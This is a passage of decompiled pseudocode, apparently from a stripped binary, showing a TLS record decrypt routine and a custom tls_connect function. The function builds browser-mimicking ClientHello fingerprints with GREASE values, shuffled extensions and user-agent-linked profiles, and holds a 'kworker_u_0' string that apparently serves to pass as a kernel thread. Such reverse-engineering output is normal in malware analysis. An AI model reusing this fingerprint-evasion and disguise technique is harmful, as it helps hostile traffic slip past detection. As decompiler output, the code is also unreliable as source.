                           in_stack_ffffbe74,&local_70,5,puVar7,local_40);
    }
    else {
      in_stack_ffffbe74 = 5;
      iVar2 = cp_open(param_1 + 0xd);
    }
    if (iVar2 < 1) {
      return 0xffffffff;
    }
    uVar5 = param_1[0x1b] + 1;
    uVar6 = iVar2 - 1;
    cVar1 = *(char *)((int)puVar7 + uVar6);
    param_1[0x1a] = (uint)(uVar5 < (uint)param_1[0x1b]) + param_1[0x1a];
    param_1[0x1b] = uVar5;
    if (cVar1 == '\x17') goto LAB_00029d74;
    if (cVar1 == '\x15') {
      return 0xffffffff;
    }
  }
  iVar2 = tls12_suite_info(*(short *)(param_1 + 1),&local_54);
  if (iVar2 < 0) {
    return 0xffffffff;
  }
  local_34 = param_1[0x1b];
  local_38 = (uint *)param_1[0x1a];
  if (local_50 == 0) {
    if (local_40 < 0x10) {
      return 0xffffffff;
    }
    if (local_54 == 0x20) {
      (*(code *)PTR_memcpy_0008ffd4)(auStack_60,param_1 + 0x15,0xc);
    }
    local_30 = (local_40 - 0x10 & 0xffff) >> 8;
    local_2c = local_40 - 0x10 & 0xff;
    iVar2 = 0;
    puVar8 = &local_48;
    do {
      DVar9 = __lshrdi3(CONCAT44(uVar10,in_stack_ffffbe74),(shift_count_type)local_38);
      uVar5 = local_2c;
      uVar6 = local_30;
      iVar2 = iVar2 + 8;
      *(char *)((int)puVar8 + 7) = (char)DVar9;
      puVar8 = (undefined4 *)((int)puVar8 + -1);
    } while (iVar2 != 0x40);
    iVar2 = 0;
    puVar3 = auStack_60;
    do {
      pbVar4 = (byte *)((int)&local_48 + iVar2);
      iVar2 = iVar2 + 1;
      puVar3[4] = *pbVar4 ^ puVar3[4];
      puVar3 = puVar3 + 1;
    } while (iVar2 != 8);
    local_64 = (undefined1)uVar5;
    local_68 = 0x1703;
    local_66 = 3;
    uStack_6b = (undefined3)local_44;
    _local_6c = CONCAT13(local_64,uStack_6b);
    local_65 = (undefined1)uVar6;
    _local_70 = CONCAT31((int3)((uint)local_48 >> 8),local_65);
    uVar6 = cp_open(param_1 + 0xd,auStack_60,0,0,&local_70,0xd,puVar7,local_40);
  }
  else {
    if (local_40 < 0x18) {
      return 0xffffffff;
    }
    local_48 = local_4170[0];
    local_44 = local_4170[1];
    (*(code *)PTR_memcpy_0008ffd4)(auStack_60,param_1 + 0x15,4);
    local_5c = local_48;
    local_58 = local_44;
    uVar6 = local_40 - 0x18 & 0xffff;
    _local_70 = CONCAT31(0x170303,(char)(uVar6 >> 8));
    _local_6c = CONCAT13((char)uVar6,uStack_6b);
    (*(code *)PTR_memcpy_0008ffd4)(&uStack_6b,&local_48,8);
    puVar7 = local_4170 + 2;
    if (local_54 == 0x20) {
      uVar10 = 0x20;
    }
    else {
      uVar10 = 0x10;
    }
    uVar6 = gcm_open_key(param_1 + 0xd,uVar10,auStack_60);
  }
  if ((int)uVar6 < 1) {
    return 0xffffffff;
  }
  uVar5 = param_1[0x1b] + 1;
  param_1[0x1a] = (uint)(uVar5 < (uint)param_1[0x1b]) + param_1[0x1a];
  param_1[0x1b] = uVar5;
LAB_00029d74:
  if (param_3 < uVar6) {
    uVar6 = param_3;
  }
  (*(code *)PTR_memcpy_0008ffd4)(param_2,puVar7,uVar6);
  return uVar6;
}

// ---- tls_connect @ 00029dfc ----
int * tls_connect(char *param_1,char *param_2,uint16_t param_3,int param_4,int param_5)

{
  char cVar1;
  short sVar2;
  ushort uVar3;
  bool bVar4;
  undefined *puVar5;
  int iVar6;
  int iVar7;
  undefined2 uVar16;
  int iVar8;
  code *pcVar9;
  code *pcVar10;
  code *pcVar11;
  short *psVar12;
  undefined4 *puVar13;
  uint uVar14;
  int *piVar15;
  byte bVar17;
  int iVar18;
  short *psVar19;
  uint uVar20;
  char *pcVar21;
  undefined1 *puVar22;
  undefined4 uVar23;
  byte *pbVar24;
  int iVar25;
  uint uVar26;
  undefined2 *puVar27;
  code *pcVar28;
  uint uVar29;
  uint uVar30;
  code *pcVar31;
  code *pcVar32;
  uint uVar33;
  int iVar34;
  char acStackY_147f0 [16];
  undefined4 uStack_147b8;
  char cStack_147b4;
  short sStack_147b3;
  char cStack_147b1;
  undefined4 uStack_147b0;
  undefined4 uStack_147ac;
  undefined4 uStack_147a8;
  undefined4 uStack_147a4;
  undefined4 uStack_147a0;
  undefined4 uStack_1479c;
  int aiStack_10098 [11832];
  undefined4 local_47b8;
  undefined4 local_47b4;
  undefined1 local_47b0;
  char local_47af [29];
  byte local_4792;
  ushort uStack_4791;
  undefined1 auStack_478e [8150];
  undefined2 local_27b8;
  undefined2 local_27b6;
  undefined1 auStack_27b4 [4096];
  undefined2 local_17b4;
  char acStack_17b2 [7];
  undefined1 auStack_17ab [25];
  undefined1 local_1792;
  undefined1 auStack_1791 [4061];
  undefined4 local_7b4;
  undefined1 auStack_7b0 [256];
  undefined4 local_6b0;
  undefined4 local_6ac;
  undefined4 local_6a8;
  undefined4 local_6a4;
  undefined4 local_6a0;
  undefined4 local_69c;
  undefined4 local_698;
  undefined4 local_694;
  undefined4 local_5e0;
  undefined1 auStack_5dc [32];
  undefined1 local_5bc;
  undefined1 auStack_510 [112];
  undefined1 auStack_4a0 [4];
  undefined2 auStack_49c [4];
  undefined1 auStack_494 [84];
  undefined2 local_440;
  undefined1 local_43e;
  undefined1 local_43d;
  undefined1 local_43c;
  undefined1 auStack_43b [59];
  undefined4 local_400;
  undefined4 local_3fc;
  undefined4 local_3f8;
  undefined1 auStack_3e0 [32];
  undefined1 auStack_3c0 [32];
  undefined1 auStack_3a0 [32];
  undefined1 auStack_380 [48];
  undefined1 auStack_350 [48];
  undefined4 local_320;
  undefined1 local_31c;
  undefined1 auStack_31b [35];
  undefined1 auStack_2f8 [32];
  undefined1 auStack_2d8 [32];
  byte local_2b8 [31];
  byte local_299;
  undefined1 auStack_298 [32];
  undefined1 auStack_278 [32];
  undefined1 auStack_258 [32];
  undefined1 auStack_238 [32];
  undefined4 local_218;
  undefined4 local_214;
  undefined4 local_210;
  undefined4 local_20c;
  undefined4 local_208;
  undefined4 local_204;
  undefined4 local_200;
  undefined4 local_1fc;
  undefined4 local_1f8;
  undefined1 local_1f4;
  undefined1 auStack_1f3 [27];
  undefined4 local_1d8;
  undefined4 local_1d4;
  undefined4 local_1d0;
  undefined4 local_1b8;
  undefined4 local_1b4;
  undefined4 local_1b0;
  undefined4 local_198;
  undefined4 local_194;
  undefined4 local_190;
  undefined4 local_18c;
  undefined4 local_188;
  undefined4 local_184;
  undefined4 local_180;
  undefined4 local_17c;
  undefined1 auStack_178 [32];
  undefined1 auStack_158 [32];
  undefined1 auStack_138 [32];
  undefined4 local_118;
  undefined4 local_114;
  undefined4 local_110;
  undefined4 local_10c;
  undefined4 local_108;
  undefined4 local_104;
  undefined4 local_100;
  undefined4 local_fc;
  byte local_f8 [31];
  byte local_d9;
  sockaddr local_d8;
  int local_c8;
  int local_c4;
  int local_c0;
  int local_bc;
  undefined4 local_b8;
  undefined4 local_b4;
  undefined4 local_b0;
  undefined4 local_ac;
  undefined4 local_a8;
  undefined4 local_a4;
  int local_a0;
  int local_9c;
  undefined4 local_94;
  undefined4 local_90;
  code *local_8c;
  uint local_88 [2];
  undefined1 local_80;
  byte local_7f;
  byte local_7e [2];
  undefined1 local_7c [4];
  code *local_78;
  code *local_74;
  code *local_70;
  code *local_6c;
  code *local_68;
  code *local_64;
  code *local_60;
  code *local_5c;
  undefined4 *local_58;
  undefined *local_54;
  undefined *local_50;
  code *local_4c;
  code *local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  int local_34;
  
  iVar6 = socket(2,2,0);
  if (iVar6 < 0) {
    return (int *)0x0;
  }
  local_c4 = param_4 / 1000;
  local_78 = (code *)&local_c8;
  local_c8 = local_c4 >> 0x1f;
  local_bc = (param_4 % 1000) * 1000;
  local_c0 = local_bc >> 0x1f;
  setsockopt(iVar6,0xffff,0x43,local_78,0x10);
  setsockopt(iVar6,0xffff,0x42,local_78,0x10);
  local_88[1] = 1;
  setsockopt(iVar6,6,1,local_88 + 1,4);
  local_d8.sa_data[2] = '\0';
  local_d8.sa_data[3] = '\0';
  local_d8.sa_data[4] = '\0';
  local_d8.sa_data[5] = '\0';
  local_d8.sa_data[6] = '\0';
  local_d8.sa_data[7] = '\0';
  local_d8.sa_data[8] = '\0';
  local_d8.sa_data[9] = '\0';
  local_d8.sa_data[10] = '\0';
  local_d8.sa_data[0xb] = '\0';
  local_d8.sa_data[0xc] = '\0';
  local_d8.sa_data[0xd] = '\0';
  local_d8.sa_data[0] = '\0';
  local_d8.sa_data[1] = '\0';
  local_d8.sa_family = 2;
  local_d8.sa_data._0_2_ = htons(param_3);
  local_d8.sa_data._2_4_ = inet_addr(param_1);
  iVar7 = connect(iVar6,&local_d8,0x10);
  if (-1 < iVar7) {
    local_74 = (code *)local_f8;
    local_78 = (code *)(PTR_LAB_00090124 + -0x7310);
    (*local_78)(local_74,0x20);
    local_f8[0] = local_f8[0] & 0xf8;
    local_d9 = local_d9 & 0x7f | 0x40;
    local_118 = 0x9000000;
    local_114 = 0;
    local_110 = 0;
    local_10c = 0;
    local_108 = 0;
    local_104 = 0;
    local_100 = 0;
    local_fc = 0;
    curve25519_dharith(local_74,auStack_138,&local_118);
    local_7b4 = 0;
    (*(code *)PTR_memset_0008fea8)(auStack_7b0,0,0xfc);
    uVar30 = 0;
    if ((param_2 != (char *)0x0) && (*param_2 != '\0')) {
      iVar7 = (*(code *)PTR_strncmp_0008ff48)
                        (param_2,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x266c,8);
      if (iVar7 == 0) {
        param_2 = param_2 + 8;
      }
      else {
        iVar7 = (*(code *)PTR_strncmp_0008ff48)
                          (param_2,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2674,7);
        if (iVar7 == 0) {
          param_2 = param_2 + 7;
        }
      }
      iVar7 = (*(code *)PTR_strchr_00090018)(param_2,0x2f);
      if (iVar7 == 0) {
        uVar30 = (*(code *)PTR_strlen_0008ff0c)(param_2);
      }
      else {
        uVar30 = iVar7 - (int)param_2;
      }
      if (0xff < uVar30) {
        uVar30 = 0xff;
      }
      (*(code *)PTR_memcpy_0008ffd4)(&local_7b4,param_2,uVar30);
    }
    (*local_78)(local_7e,1);
    uVar33 = (uint)local_7e[0] % 6;
    local_7e[0] = (byte)uVar33;
    (*local_78)(auStack_158,0x20);
    (*local_78)(&local_7f,1);
    iVar7 = 0;
    if (((local_7f & 3) != 0) && (iVar7 = 0x10, (local_7f & 3) != 1)) {
      iVar7 = 0x20;
    }
    (*local_78)(auStack_178,iVar7);
    uVar16 = pick_grease();
    local_6c = (code *)pick_grease();
    local_54 = (undefined *)pick_grease();
    local_50 = (undefined *)pick_grease();
    local_4c = (code *)pick_grease();
    local_17b4 = 0x303;
    (*(code *)PTR_memcpy_0008ffd4)(acStack_17b2,auStack_158,0x20);
    local_1792 = (undefined1)iVar7;
    (*(code *)PTR_memcpy_0008ffd4)(auStack_1791,auStack_178,iVar7);
    puVar5 = PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120;
    iVar18 = iVar7 + 0x25;
    if (*(int *)(PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + uVar33 * 0x10c + 0x7e7c) != 0) {
      auStack_1791[iVar7 + 2] = (char)((ushort)uVar16 >> 8);
      iVar18 = iVar7 + 0x27;
      auStack_1791[iVar7 + 3] = (char)uVar16;
    }
    iVar34 = uVar33 * 0x10c;
    iVar25 = 0;
    local_5c = (code *)(PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + iVar34 + 0x7dc4);
    iVar8 = *(int *)(local_5c + 0x2c);
    pcVar21 = acStack_17b2 + iVar18 + -2;
    puVar27 = (undefined2 *)(PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + iVar34 + 0x7dc4);
    while (bVar4 = iVar25 < iVar8, iVar25 = iVar25 + 1, bVar4) {
      uVar16 = *puVar27;
      *pcVar21 = (char)((ushort)uVar16 >> 8);
      pcVar21[1] = (char)uVar16;
      puVar27 = puVar27 + 1;
      pcVar21 = pcVar21 + 2;
    }
    if (iVar8 < 0) {
      iVar8 = 0;
    }
    iVar8 = iVar8 * 2;
    local_58 = (undefined4 *)(iVar18 + iVar8);
    local_34 = iVar8 + 2 + iVar18;
    iVar25 = ((iVar18 + iVar8) - (iVar7 + 0x23)) + -2;
    auStack_1791[iVar7] = (char)((uint)iVar25 >> 8);
    auStack_1791[iVar7 + 1] = (char)iVar25;
    acStack_17b2[iVar18 + iVar8 + -2] = '\x01';
    *(undefined1 *)((int)&uStack_147b8 + (int)&__DT_SYMTAB[0x1c7].st_name + iVar8 + iVar18 + 1) = 0;
    local_68 = (code *)((int)local_58 + 4);
    pcVar9 = *(code **)(PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + uVar33 * 0x10c + 0x7e1c);
    local_74 = pcVar9;
    (*(code *)PTR_memcpy_0008ffd4)
              (&uStack_147b8,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + iVar34 + 0x7df4,
               (int)pcVar9 * 2);
    (*local_78)(&local_47b8,local_74);
    local_64 = local_74 + -1;
    psVar19 = (short *)&uStack_147b8;
    for (pcVar10 = (code *)0x0; (int)pcVar10 < (int)local_74; pcVar10 = pcVar10 + 1) {
      sVar2 = *psVar19;
      psVar19 = psVar19 + 1;
      if (sVar2 == 0x15) {
        if (local_64 != pcVar10) {
          psVar19 = (short *)((int)&uStack_147b8 + local_64 * 2);
          sVar2 = *psVar19;
          *psVar19 = 0x15;
          *(short *)((int)&uStack_147b8 + pcVar10 * 2) = sVar2;
        }
        break;
      }
    }
    psVar19 = (short *)((int)&uStack_147b8 + pcVar9 * 2);
    for (pcVar10 = local_74 + -2; 0 < (int)pcVar10; pcVar10 = pcVar10 + -1) {
      if (pcVar10 + 1 == (code *)0x0) {
        trap(0x1c00);
      }
      sVar2 = psVar19[-2];
      psVar12 = (short *)((int)&uStack_147b8 +
                         ((int)(uint)(byte)*(code *)((int)&local_47b8 + (int)pcVar10) %
                         (int)(pcVar10 + 1)) * 2);
      psVar19[-2] = *psVar12;
      *psVar12 = sVar2;
      psVar19 = psVar19 + -1;
    }
    local_60 = (code *)((uint)local_6c >> 8 & 0xff);
    local_38 = (uint)local_4c >> 8 & 0xff;
    local_3c = (uint)local_50 >> 8 & 0xff;
    local_44 = ((uVar30 & 0xffff) + 5 & 0xffff) >> 8;
    local_40 = ((uVar30 & 0xffff) + 3 & 0xffff) >> 8;
    local_48 = (code *)((uint)local_54 >> 8 & 0xff);
    pcVar9 = local_68;
    for (local_70 = (code *)0x0; (int)local_70 < (int)local_74; local_70 = local_70 + 1) {
      uVar3 = *(ushort *)((int)&uStack_147b8 + (int)local_70 * 2);
      pcVar10 = pcVar9;
      if (uVar3 == 0xaa) {
        if (local_70 == (code *)0x0) {
          if (*(int *)(puVar5 + uVar33 * 0x10c + 0x7e8c) != 0) goto LAB_0002b010;
          if (local_64 != (code *)0x0) goto LAB_0002b0d0;
LAB_0002b064:
          if (*(int *)(puVar5 + uVar33 * 0x10c + 0x7e90) == 0) goto LAB_0002b0f4;
          *(code *)((int)&local_17b4 + (int)pcVar9) = SUB41(local_48,0);
          pcVar21 = "1";
        }
        else {
          if (local_64 == local_70) goto LAB_0002b064;
LAB_0002b0f4:
          if (*(int *)(puVar5 + uVar33 * 0x10c + 0x7e8c) == 0) goto LAB_0002b0d0;
LAB_0002b010:
          *(code *)((int)&local_17b4 + (int)pcVar9) = SUB41(local_60,0);
          pcVar21 = "kworker_u_0";
        }
        pcVar9[(int)&local_17b4 + 1] = SUB41(*(undefined4 *)(acStackY_147f0 + (int)pcVar21),0);
        acStack_17b2[(int)pcVar9] = '\0';
LAB_0002b0b8:
        pcVar31 = pcVar9 + 4;
        (acStack_17b2 + 1)[(int)pcVar9] = '\x01';
        pcVar10 = pcVar9 + 5;
LAB_0002b0c4:
        *(code *)((int)&local_17b4 + (int)pcVar31) = (code)0x0;
      }
      else {
        if (uVar3 == 0) {
          if (uVar30 != 0) {
            acStack_17b2[(int)pcVar9] = (char)local_44;
            cVar1 = (char)uVar30;
            (acStack_17b2 + 1)[(int)pcVar9] = cVar1 + '\x05';
            (acStack_17b2 + 3)[(int)pcVar9] = cVar1 + '\x03';
            (acStack_17b2 + 6)[(int)pcVar9] = cVar1;
            *(code *)((int)&local_17b4 + (int)pcVar9) = (code)0x0;
            pcVar9[(int)&local_17b4 + 1] = (code)0x0;
            (acStack_17b2 + 2)[(int)pcVar9] = (char)local_40;
            (acStack_17b2 + 4)[(int)pcVar9] = '\0';
            (acStack_17b2 + 5)[(int)pcVar9] = '\0';
            (*(code *)PTR_memcpy_0008ffd4)
                      ((code *)((int)&local_17b4 + (int)(pcVar9 + 9)),&local_7b4,uVar30);
            pcVar10 = pcVar9 + 9 + uVar30;
          }
          goto LAB_0002b0d0;
        }
        if (0x33 < uVar3) {
          if (uVar3 == 0x44cd) {
            if (param_5 == 0) {
              uVar16 = *(undefined2 *)(puVar5 + uVar33 * 0x10c + 0x7e60);
              pcVar9[(int)&local_17b4 + 1] = SUB21(uVar16,0);
              (acStack_17b2 + 1)[(int)pcVar9] = '\x03';
              *(code *)((int)&local_17b4 + (int)pcVar9) = SUB21((ushort)uVar16 >> 8,0);
              (acStack_17b2 + 2)[(int)pcVar9] = '\x02';
              acStack_17b2[(int)pcVar9] = '\0';
              (acStack_17b2 + 3)[(int)pcVar9] = 'h';
              pcVar10 = pcVar9 + 7;
              (acStack_17b2 + 4)[(int)pcVar9] = '2';
            }
            goto LAB_0002b0d0;
          }
          if (uVar3 != 0xff01) {
            if ((uVar3 == 0xfe) && (*(int *)(puVar5 + uVar33 * 0x10c + 0x7e64) != 0)) {
              *(code *)((int)&local_17b4 + (int)pcVar9) = (code)0xfe;
              pcVar9[(int)&local_17b4 + 1] = (code)0xd;
              (acStack_17b2 + 1)[(int)pcVar9] = '\x15';
              (acStack_17b2 + 4)[(int)pcVar9] = '\x01';
              acStack_17b2[(int)pcVar9] = '\0';
              (acStack_17b2 + 2)[(int)pcVar9] = '\0';
              (acStack_17b2 + 3)[(int)pcVar9] = '\0';
              (acStack_17b2 + 5)[(int)pcVar9] = '\0';
              (acStack_17b2 + 6)[(int)pcVar9] = '\0';
              (*local_78)((code *)((int)&local_17b4 + (int)(pcVar9 + 9)),0x10);
              pcVar10 = pcVar9 + 0x19;
            }
            goto LAB_0002b0d0;
          }
          *(code *)((int)&local_17b4 + (int)pcVar9) = (code)0xff;
          pcVar9[(int)&local_17b4 + 1] = (code)0x1;
          acStack_17b2[(int)pcVar9] = '\0';
          goto LAB_0002b0b8;
        }
        if (uVar3 < 10) {
          if (uVar3 != 5) goto LAB_0002b0d0;
          pcVar9[(int)&local_17b4 + 1] = (code)0x5;
          (acStack_17b2 + 1)[(int)pcVar9] = '\x05';
          (acStack_17b2 + 2)[(int)pcVar9] = '\x01';
          pcVar31 = pcVar9 + 8;
          *(code *)((int)&local_17b4 + (int)pcVar9) = (code)0x0;
          acStack_17b2[(int)pcVar9] = '\0';
          (acStack_17b2 + 3)[(int)pcVar9] = '\0';
          (acStack_17b2 + 4)[(int)pcVar9] = '\0';
          (acStack_17b2 + 5)[(int)pcVar9] = '\0';
          pcVar10 = pcVar9 + 9;
          goto LAB_0002b0c4;
        }
        if ((ushort)(uVar3 - 10) < 0x2a) {
          piVar15 = (int *)(*(code *)(self_path +
                                     *(int *)(PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 +
                                             (uint)(ushort)(uVar3 - 10) * 4 + 0x7cfc) + 0xbe8))();
          return piVar15;
        }
      }
LAB_0002b0d0:
      pcVar9 = pcVar10;
    }
    acStack_17b2[local_34 + -2] = (char)((uint)((int)pcVar9 - (int)local_68) >> 8);
    (acStack_17b2 + 1)[(int)local_58] = (char)((int)pcVar9 - (int)local_68);
    pcVar10 = (code *)0xffffffff;
    if (pcVar9 < (code *)0x1001) {
      pcVar10 = pcVar9;
    }
    local_27b6 = SUB42(pcVar10,0);
    local_27b8 = 0x100;
    (*(code *)PTR_memcpy_0008ffd4)(auStack_27b4,&local_17b4,pcVar10);
    local_5c = (code *)(PTR_LAB_00090124 + -0x73c0);
    iVar7 = (*local_5c)(iVar6,0x16,&local_27b8,pcVar10 + 4);
    if (-1 < iVar7) {
      local_6c = (code *)(PTR_LAB_0008feb0 + 0x6930);
      (*local_6c)(auStack_510);
      local_74 = (code *)(PTR_LAB_0008feb0 + 0x69a8);
      (*local_74)();
      local_60 = (code *)(PTR_LAB_00090124 + -0x7740);
      iVar7 = (*local_60)(iVar6,&local_80,&local_47b8,local_88);
      uVar30 = local_88[0];
      if ((((-1 < iVar7) && (local_80 != (code)0x15)) && (local_80 == (code)0x16)) &&
         ((((*local_74)(auStack_510,&local_47b8,local_88[0]), 3 < uVar30 &&
           (local_47b8._0_1_ == (code)0x2)) && (local_47b4._0_2_ == 0x303)))) {
        uVar33 = (uint)local_4792;
        local_78 = (code *)(uint)*(ushort *)((int)&uStack_4791 + uVar33);
        pcVar9 = (code *)(uVar33 + 0x28);
        if (pcVar9 <= (code *)(uVar30 - 4)) {
          local_64 = (code *)0x0;
          pcVar31 = pcVar9 + CONCAT11(auStack_478e[uVar33],auStack_478e[uVar33 + 1]);
          local_198 = 0;
          local_194 = 0;
          local_190 = 0;
          local_18c = 0;
          local_188 = 0;
          local_184 = 0;
          local_180 = 0;
          local_17c = 0;
          local_68 = (code *)0x0;
          puVar13 = &local_198;
          pcVar10 = pcVar9;
LAB_0002a900:
          pcVar11 = pcVar10;
          pcVar32 = pcVar11 + 4;
          if (pcVar32 <= pcVar31) {
            pcVar28 = (code *)(uint)*(ushort *)(pcVar11 + (int)&local_47b4 + 2);
            if (*(short *)((int)&local_47b4 + (int)pcVar11) != 0x33) goto LAB_0002bb88;
            if ((code *)0x23 < pcVar28) {
              local_70 = pcVar28;
              puVar13 = (undefined4 *)
                        (*(code *)PTR_memcpy_0008ffd4)(puVar13,local_47af + 3 + (int)pcVar11,0x20);
              local_68 = (code *)0x1;
              pcVar28 = local_70;
            }
            goto LAB_0002bb80;
          }
          if (local_78 + -0x1301 < (code *)0x5) {
            if (local_68 != (code *)0x0) {
              local_70 = (code *)local_f8;
              curve25519_dharith(local_70,&local_1b8,&local_198);
              (*(code *)PTR_memset_0008fea8)(local_70,0,0x20);
              (*(code *)PTR_memcpy_0008ffd4)(&local_6b0,auStack_510,0x70);
              local_70 = (code *)(PTR_LAB_0008feb0 + 0x6a68);
              (*local_70)(&local_6b0,&local_1d8);
              (*local_6c)(&uStack_147b8);
              local_58 = &local_1f8;
              (*local_70)();
              local_6c = (code *)(PTR_LAB_00090124 + -0x7efc);
              local_218 = 0;
              local_214 = 0;
              local_210 = 0;
              local_20c = 0;
              local_208 = 0;
              local_204 = 0;
              local_200 = 0;
              local_1fc = 0;
              uStack_147b8 = 0;
              _cStack_147b4 = 0;
              uStack_147b0 = 0;
              uStack_147ac = 0;
              uStack_147a8 = 0;
              uStack_147a4 = 0;
              uStack_147a0 = 0;
              uStack_1479c = 0;
              (*local_6c)(&uStack_147b8,0x20,&local_218,0x20);
              local_50 = PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120;
              hkdf_expand_label(auStack_238,
                                PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c60,local_58,
                                0x20);
              local_58 = (undefined4 *)auStack_278;
              (*local_6c)(auStack_258,0x20,&local_1b8,0x20);
              (*(code *)PTR_memset_0008fea8)(&local_1b8,0,0x20);
              hkdf_expand_label(local_58,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c68,
                                &local_1d8,0x20);
              hkdf_expand_label(local_58,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c78,
                                &local_1d8,0x20);
              local_58 = (undefined4 *)PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120;
              local_4c = (code *)auStack_298;
              hkdf_expand_label(local_4c,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c88,0
                                ,0);
              local_54 = PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120;
              hkdf_expand_label(local_4c,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c8c,0
                                ,0);
              local_4c = (code *)local_2b8;
              hkdf_expand_label(local_4c,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c88,0
                                ,0);
              hkdf_expand_label(local_4c,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7c8c,0
                                ,0);
              local_4c = (code *)(PTR_LAB_00090124 + -0x762c);
              local_48 = (code *)(PTR_LAB_0008feb0 + 0x7e5c);
              iVar7 = 0;
              uVar30 = 0;
              while ((iVar18 = (*local_60)(iVar6,&local_80,&local_47b8,local_88), -1 < iVar18 &&
                     (local_80 != (code)0x15))) {
                if (local_80 == (code)0x17) {
                  uStack_147b8 = CONCAT31(0x170303,(char)(local_88[0] >> 8));
                  _cStack_147b4 = CONCAT13((char)local_88[0],_sStack_147b3);
                  if (local_78 == (code *)0x1301) {
                    iVar18 = (*local_48)(auStack_2f8,0x10,&local_b8);
                  }
                  else {
                    iVar18 = (*local_4c)(auStack_2f8,&local_b8,iVar7,uVar30);
                  }
                  if (-1 < iVar18) {
                    local_44 = iVar18 - 1;
                    (*local_74)(auStack_510,&local_47b8);
                    iVar18 = 0;
                    while( true ) {
                      uVar33 = iVar18 + 4;
                      if (local_44 < uVar33) break;
                      cVar1 = *(char *)((int)&local_47b8 + iVar18);
                      uVar14 = (uint)*(byte *)((int)&local_47b8 + iVar18 + 1) << 0x10 |
                               (uint)*(byte *)((int)&local_47b8 + iVar18 + 2) << 8 |
                               (uint)*(byte *)((int)&local_47b8 + iVar18 + 3);
                      if (cVar1 == '\b') {
                        uVar26 = uVar33 + uVar14;
                        uVar20 = iVar18 + 6;
                        if ((uVar26 <= local_44) && (uVar20 <= uVar26)) {
                          uVar33 = CONCAT11(*(undefined1 *)((int)&local_47b8 + uVar33),
                                            (&local_47b0)[iVar18 + -3]) + uVar20;
                          uVar29 = iVar18 + 10;
                          if (uVar33 <= uVar26) goto LAB_0002bc94;
                          while( true ) {
                            uVar29 = uVar20 + 4;
                            uVar33 = uVar26;
LAB_0002bc94:
                            uVar26 = uVar33;
                            if (uVar26 < uVar29) break;
                            uVar33 = (uint)*(ushort *)((int)&local_47b8 + uVar20 + 2);
                            if ((((*(short *)((int)&local_47b8 + uVar20) == 0x10) && (4 < uVar33))
                                && ((&local_47b0)[uVar20 - 2] == '\x02')) &&
                               (((&local_47b0)[uVar20 - 1] == 'h' && ((&local_47b0)[uVar20] == '2'))
                               )) {
                              local_64 = local_68;
                            }
                            uVar20 = uVar33 + uVar29;
                          }
                        }
                      }
                      else if ((cVar1 == '\x14') && (uVar14 == 0x20)) {
                        local_4c = (code *)auStack_510;
                        local_60 = (code *)&local_6b0;
                        (*(code *)PTR_memcpy_0008ffd4)(local_60,local_4c,0x70);
                        local_68 = (code *)&local_6b0;
                        (*local_70)(local_68,&local_320);
                        local_74 = (code *)auStack_350;
                        hkdf_expand_label(auStack_278,local_50 + 0x7c60,&local_1f8,0x20);
                        (*local_6c)(local_74,0x20,&local_218,0x20);
                        hkdf_expand_label(auStack_380,
                                          PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7cd0,
                                          &local_320,0x20);
                        hkdf_expand_label(auStack_380,
                                          PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7ce0,
                                          &local_320,0x20);
                        hkdf_expand_label(auStack_298,
                                          PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + 0x7cf0,
                                          0,0);
                        (*(code *)PTR_memcpy_0008ffd4)(local_60,local_4c,0x70);
                        (*local_70)(local_68,&local_320);
                        (*local_6c)(&local_440,0x20,&local_320,0x20);
                        local_5e0 = 0x14000020;
                        (*(code *)PTR_memcpy_0008ffd4)(auStack_5dc,auStack_4a0,0x20);
                        local_5bc = 0x16;
                        local_a0 = 0x17030300;
                        local_9c = CONCAT13(0x35,local_9c._1_3_);
                        if (local_78 == (code *)0x1301) {
                          gcm_seal_key_constprop_0(auStack_2d8,0x10,&local_ac);
                        }
                        else {
                          cp_seal_constprop_0(auStack_2d8,&local_ac,0,0);
                        }
                        (*local_5c)(iVar6,0x17,&uStack_147b8,local_94);
                        piVar15 = (int *)malloc(0x5098);
                        if (piVar15 == (int *)0x0) goto LAB_0002c090;
                        *piVar15 = iVar6;
                        *(short *)(piVar15 + 1) = (short)local_78;
                        *(undefined2 *)((int)piVar15 + 6) = 0x304;
                        local_78 = (code *)auStack_3c0;
                        *(byte *)(piVar15 + 0x1c) = local_7e[0];
                        piVar15[0x1d] = (int)local_64;
                        hkdf_expand_label(local_78,(undefined *)((int)local_58 + 0x7c88),0,0);
                        hkdf_expand_label(local_78,local_54 + 0x7c8c,0,0);
                        local_78 = (code *)&local_400;
                        hkdf_expand_label(local_78,(undefined *)((int)local_58 + 0x7c88),0,0);
                        hkdf_expand_label(local_78,local_54 + 0x7c8c,0,0);
                        iVar6 = 0;
                        goto LAB_0002c258;
                      }
                      iVar18 = iVar18 + uVar14 + 4;
                    }
                    iVar7 = (uint)(uVar30 + 1 < uVar30) + iVar7;
                    uVar30 = uVar30 + 1;
                  }
                }
              }
            }
          }
          else {
            iVar18 = 0x10000;
            iVar7 = tls12_suite_info(local_78,&local_a0);
            if (-1 < iVar7) {
              iVar7 = *(int *)((int)aiStack_10098 + iVar18);
              local_6c = (code *)0x0;
              for (; pcVar9 + 4 <= pcVar31;
                  pcVar9 = pcVar9 + 4 + *(ushort *)(pcVar9 + (int)&local_47b4 + 2)) {
